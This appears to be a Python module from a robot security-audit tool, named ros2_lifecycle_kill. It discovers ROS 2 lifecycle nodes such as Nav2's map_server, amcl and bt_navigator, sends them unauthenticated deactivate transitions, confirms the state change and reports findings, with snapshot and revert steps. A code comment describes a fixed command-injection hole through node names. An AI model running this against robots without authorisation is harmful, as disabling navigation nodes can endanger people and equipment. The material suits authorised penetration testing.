"""
ros2_lifecycle_kill: Send state transitions to ROS 2 lifecycle nodes.
Can deactivate, clean up, or shut down critical nodes.

Lifecycle nodes are common in Nav2 (map_server, amcl, bt_navigator, etc.).
"""
from __future__ import annotations

import json
import os
import re
import subprocess

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams

_ROS_NAME_RE = re.compile(r"^[A-Za-z0-9_/~-]+$")

# Available lifecycle transitions (standard ROS 2 lifecycle_msgs/msg/Transition IDs)
LIFECYCLE_TRANSITIONS = {
    "configure": "1",
    "cleanup": "2",
    "activate": "3",
    "deactivate": "4",
    "shutdown": "5",
}

# Common critical nodes in Nav2
_CRITICAL_LIFECYCLE_NODES = [
    "map_server", "amcl", "bt_navigator", "nav2_controller",
    "nav2_planner", "nav2_recoveries", "lifecycle_manager",
    "nav2_lifecycle_manager_navigation", "nav2_lifecycle_manager_localization",
]

# Expected state after each transition — to verify the actual effect instead
# of trusting `rc==0`/the "successful" substring in CLI stdout, which only
# confirms the CALL was accepted, not that the node actually changed state.
_EXPECTED_STATE_AFTER = {
    "configure": "inactive",
    "cleanup": "unconfigured",
    "activate": "active",
    "deactivate": "inactive",
    "shutdown": "finalized",
}


def _run_bash(cmd: str, env: dict, timeout: int = 10) -> tuple[str, str, int]:
    result = subprocess.run(
        ["bash", "-c", f"source /opt/ros/humble/setup.bash && {cmd}"],
        capture_output=True, text=True, timeout=timeout, env=env,
    )
    return result.stdout.strip(), result.stderr.strip(), result.returncode


class ROS2LifecycleKillModule(AttackModule):
    MODULE_NAME = "ros2_lifecycle_kill"
    SUPPORTS_SNAPSHOT = True
    ROS_VERSION = "2"
    PHASE = "exploit"
    DEFAULT_DURATION = 5
    DESCRIPTION = "Send lifecycle transitions (deactivate/shutdown) to managed ROS 2 nodes."
    REQUIRED_PARAMS = []
    OPTIONAL_PARAMS = []

    def validate_params(self, params: TargetParams) -> None:
        pass

    def snapshot(self, params: TargetParams) -> dict | None:
        """Capture active lifecycle nodes so they can be reactivated."""
        env = {**os.environ, "ROS_DOMAIN_ID": str(int(params.ros_domain_id))}
        list_out, _, _ = _run_bash("ros2 lifecycle nodes", env)
        nodes = [n.strip() for n in list_out.splitlines() if n.strip() and not n.startswith("WARNING")]
        active = []
        for node in nodes:
            # Same filter already applied in run() (around line 151) but
            # missing here: node comes from DDS discovery, and without this check
            # a hostile node name was interpolated without validation into the
            # _run_bash bash -c (critical severity).
            if not _ROS_NAME_RE.match(node.lstrip("/")):
                continue
            state, _, _ = _run_bash(f"ros2 lifecycle get {node}", env, timeout=6)
            if "active" in state.lower():
                active.append(node)
        return {"active_nodes": active}

    def revert(self, snapshot: dict, params: TargetParams) -> str:
        env = {**os.environ, "ROS_DOMAIN_ID": str(int(params.ros_domain_id))}
        restored = []
        for node in snapshot.get("active_nodes", []):
            if not _ROS_NAME_RE.match(node.lstrip("/")):
                continue
            _, _, rc = _run_bash(f"ros2 lifecycle set {node} activate", env, timeout=8)
            if rc == 0:
                restored.append(node)
        return f"Reactivated {len(restored)} lifecycle node(s): {', '.join(restored) or 'none'}"

    def run(self, params: TargetParams) -> AuditReportSchema:
        env = {**os.environ, "ROS_DOMAIN_ID": str(int(params.ros_domain_id))}
        target_transition = "deactivate"  # Default — deactivate is reversible.

        findings: list[Finding] = []
        evidence: dict = {
            "domain_id": params.ros_domain_id,
            "lifecycle_nodes": [],
            "transitions_sent": [],
        }

        self.log.info(f"Enumerating lifecycle nodes (domain_id={params.ros_domain_id})...")

        # List lifecycle nodes
        list_out, _, _ = _run_bash("ros2 lifecycle nodes", env)
        lc_nodes = [n.strip() for n in list_out.splitlines() if n.strip() and not n.startswith("WARNING")]

        # If there are no lifecycle nodes, look for nodes with critical names
        if not lc_nodes:
            nodes_out, _, _ = _run_bash("ros2 node list", env)
            all_nodes = [n.strip() for n in nodes_out.splitlines() if n.strip() and not n.startswith("WARNING")]
            # Try get-state on known nodes
            for node in all_nodes:
                short = node.lstrip("/")
                if any(crit in short for crit in _CRITICAL_LIFECYCLE_NODES):
                    lc_nodes.append(node)

        evidence["lifecycle_nodes"] = lc_nodes
        self.log.info(f"Lifecycle nodes found: {len(lc_nodes)}")

        if not lc_nodes:
            findings.append(
                Finding(
                    title="No active lifecycle nodes found",
                    description="There are no managed lifecycle nodes in the domain, or the robot does not use Nav2.",
                    evidence=f"domain_id={params.ros_domain_id}",
                    severity=Severity.INFO,
                )
            )
            return AuditReportSchema(
                session_id=params.audit_session_id,
                module_name=self.MODULE_NAME,
                severity=Severity.INFO,
                summary="No lifecycle nodes were found.",
                findings=findings,
                raw_output=json.dumps(evidence, indent=2),
                success=True,
            )

        # Get the current state of each node
        findings.append(
            Finding(
                title=f"{len(lc_nodes)} lifecycle node(s) exposed (transition not yet confirmed)",
                description="ROS 2 lifecycle nodes accept state transitions without authentication. "
                            "Any client could deactivate or shut down critical navigation nodes. "
                            "CRITICAL severity only if a transition is confirmed effective (see per-node findings).",
                evidence=", ".join(lc_nodes[:10]),
                severity=Severity.HIGH,
                confidence="potential",
            )
        )

        for node in lc_nodes[:5]:
            if not _ROS_NAME_RE.match(node.lstrip("/")):
                continue

            # Get current state
            state_out, _, _ = _run_bash(f"ros2 lifecycle get {node}", env)
            self.log.info(f"  {node}: current state = {state_out}")

            # Attempt to deactivate.
            self.log.warning(f"[LIFECYCLE KILL] Sending '{target_transition}' to {node}...")
            trans_out, trans_err, rc = _run_bash(
                f"ros2 lifecycle set {node} {target_transition} 2>&1",
                env, timeout=8
            )

            result_entry = {
                "node": node,
                "state_before": state_out,
                "transition": target_transition,
                "output": trans_out[:300],
                "rc": rc,
            }
            evidence["transitions_sent"].append(result_entry)

            accepted = rc == 0 or "Transitioning" in trans_out or "successful" in trans_out.lower()
            if accepted:
                # `rc==0`/CLI output only confirms that the CALL was accepted,
                # not that the node changed state — query the actual state again
                # before claiming "confirmed". The process remains alive in any case
                # (lifecycle does not kill the process): publishers/timers NOT managed
                # by the lifecycle framework (`create_publisher` instead of
                # `create_lifecycle_publisher`) may continue publishing despite the
                # transition — do not claim either outcome without measuring it.
                state_after, _, _ = _run_bash(f"ros2 lifecycle get {node}", env, timeout=6)
                expected = _EXPECTED_STATE_AFTER.get(target_transition, "")
                state_confirmed = expected and expected in state_after.lower()
                self.log.warning(f"[LIFECYCLE KILL] Transition accepted on {node}: {trans_out} (state after: {state_after})")
                findings.append(
                    Finding(
                        title=f"Lifecycle node transitioned: {node}",
                        description=(
                            f"Transition '{target_transition}' {'confirmed by state re-query' if state_confirmed else 'was accepted but the new state was not confirmed'} "
                            f"on node '{node}'. The process remains alive — this pauses lifecycle-managed publishers/timers "
                            f"but does NOT kill the node or affect regular publishers "
                            f"in the same process (a real Nav2 risk if a node mixes both types)."
                        ),
                        evidence=f"Previous state: {state_out} → {target_transition}: {trans_out[:200]} → state after: {state_after[:100]}",
                        severity=Severity.CRITICAL if state_confirmed else Severity.HIGH,
                        confidence="confirmed" if state_confirmed else "potential",
                    )
                )
            else:
                self.log.info(f"  Transition rejected or node is in an incompatible state: {trans_err[:100]}")
                findings.append(
                    Finding(
                        title=f"Lifecycle transition attempted on {node}",
                        description=f"Attempted '{target_transition}' on '{node}'. Current state does not allow this transition.",
                        evidence=f"State: {state_out}, error: {trans_err[:200]}",
                        severity=Severity.HIGH,
                        confidence="potential",
                    )
                )

        severity = Severity.CRITICAL if any(f.severity == Severity.CRITICAL for f in findings) else Severity.HIGH

        self.log.success(f"Lifecycle kill complete: {len(evidence['transitions_sent'])} transitions, {len(findings)} findings")

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=f"{len(lc_nodes)} lifecycle nodes. {len(evidence['transitions_sent'])} transitions sent.",
            findings=findings,
            raw_output=json.dumps(evidence, indent=2),
            success=True,
        )
